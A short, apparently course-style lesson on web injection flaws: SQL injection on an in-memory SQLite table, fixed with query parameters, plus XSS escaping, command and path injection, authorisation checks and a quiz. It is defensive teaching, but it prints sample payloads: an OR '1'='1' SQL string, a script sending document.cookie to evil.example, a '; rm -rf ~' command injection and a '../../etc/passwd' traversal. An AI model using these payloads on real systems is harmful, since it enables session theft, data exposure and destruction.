---
title: Injection and other web flaws
minutes: 30
summary: SQL injection shown on a real database and fixed with parameters, cross-site scripting and escaping, command and path injection, and checking who may do what on every request.
---

## SQL injection

**Injection** happens when input is pasted into code that another system runs, so the input can change the code. The classic case is SQL built with string formatting. This sign-in check uses a real SQLite database:

```python run
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT, is_admin INTEGER)")
db.executemany("INSERT INTO users VALUES (?, ?, ?)", [("ana", "x1", 0), ("admin", "z9", 1)])

def find_user_unsafe(name):
    query = f"SELECT name, is_admin FROM users WHERE name = '{name}'"
    print("runs:", query)
    return db.execute(query).fetchall()

print(find_user_unsafe("ana"))
print(find_user_unsafe("nobody' OR '1'='1"))
```
```output
runs: SELECT name, is_admin FROM users WHERE name = 'ana'
[('ana', 0)]
runs: SELECT name, is_admin FROM users WHERE name = 'nobody' OR '1'='1'
[('ana', 0), ('admin', 1)]
```

The quote in the input ended the text, and `OR '1'='1'` made the condition true for every row: the attacker sees every user, admin included. With other inputs they could change or delete data.

## The fix: parameters

Never build SQL from input. Use **parameters** (`?` in sqlite3, `%s` or `:name` elsewhere): the query and the values go to the database separately, and a value can never become code.

```python run
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT, is_admin INTEGER)")
db.executemany("INSERT INTO users VALUES (?, ?, ?)", [("ana", "x1", 0), ("admin", "z9", 1)])

def find_user(name):
    return db.execute("SELECT name, is_admin FROM users WHERE name = ?", (name,)).fetchall()

print(find_user("ana"))
print(find_user("nobody' OR '1'='1"))
```
```output
[('ana', 0)]
[]
```

The same input is now just a strange name that matches no one. ORMs and query builders use parameters for you.

## Cross-site scripting (XSS)

The same mistake in HTML: a comment containing `<script>` is shown on a page as part of the page, and the browser runs it, with access to the visitor's session. The fix is to **escape** text before putting it in HTML, so `<` becomes `&lt;` and is shown, not run.

```python run
import html

comment = 'Nice! <script>fetch("https://evil.example/?c=" + document.cookie)</script>'
print("<p>" + comment + "</p>")               # unsafe: the browser would run the script
print("<p>" + html.escape(comment) + "</p>")  # safe: shown as text
```
```output
<p>Nice! <script>fetch("https://evil.example/?c=" + document.cookie)</script></p>
<p>Nice! &lt;script&gt;fetch(&quot;https://evil.example/?c=&quot; + document.cookie)&lt;/script&gt;</p>
```

Template engines and frameworks such as React escape by default; the danger is in the places that turn it off (`innerHTML`, `dangerouslySetInnerHTML`, `|safe`).

## Commands and paths

Input pasted into a shell command can run other commands (`; rm -rf ~`): pass arguments as a list, never through a shell string. Input used as a file name can climb out of its folder with `../`:

```python run
from pathlib import PurePosixPath

UPLOADS = PurePosixPath("/srv/uploads")

def safe_path(name):
    parts = []
    for p in (UPLOADS / name).parts:
        if p == "..":
            parts = parts[:-1]          # what the operating system would do
        else:
            parts.append(p)
    resolved = PurePosixPath(*parts)
    if UPLOADS not in resolved.parents:
        raise ValueError(f"refused: {name!r} leaves the uploads folder")
    return resolved

print(safe_path("photo.png"))
try:
    print(safe_path("../../etc/passwd"))
except ValueError as e:
    print(e)
```
```output
/srv/uploads/photo.png
refused: '../../etc/passwd' leaves the uploads folder
```

## Who may do what

Many real breaches are not clever at all: a page checks that you are signed in, but not that the order you ask for is **yours**, so changing `/orders/41` to `/orders/42` shows someone else's. Check **authorisation** on the server, on every request, for every object.

<!-- quiz -->
1. Why does `f"... WHERE name = '{name}'"` allow SQL injection?
   - [x] The input becomes part of the SQL code, so a quote in it can change the query
   - [ ] f-strings are slow
   - [ ] SQLite has a bug
   > Mixing code and data lets data act as code.
2. What fixes SQL injection?
   - [ ] Removing the word OR from inputs
   - [x] Query parameters, which send the values separately from the query
   - [ ] Hashing the query
   > With parameters, a value can never become code.
3. How do you show a user's comment safely in HTML?
   - [x] Escape it, so characters like `<` are shown instead of interpreted
   - [ ] Remove the word script
   - [ ] Show it in bold
   > Escaping turns markup into plain text.
4. A user opens `/invoices/1002` and sees another customer's invoice. What is missing?
   - [ ] Encryption
   - [x] A server-side check that the invoice belongs to the signed-in user
   - [ ] A longer session token
   > Being signed in is not the same as being allowed to see every object.
<!-- /quiz -->
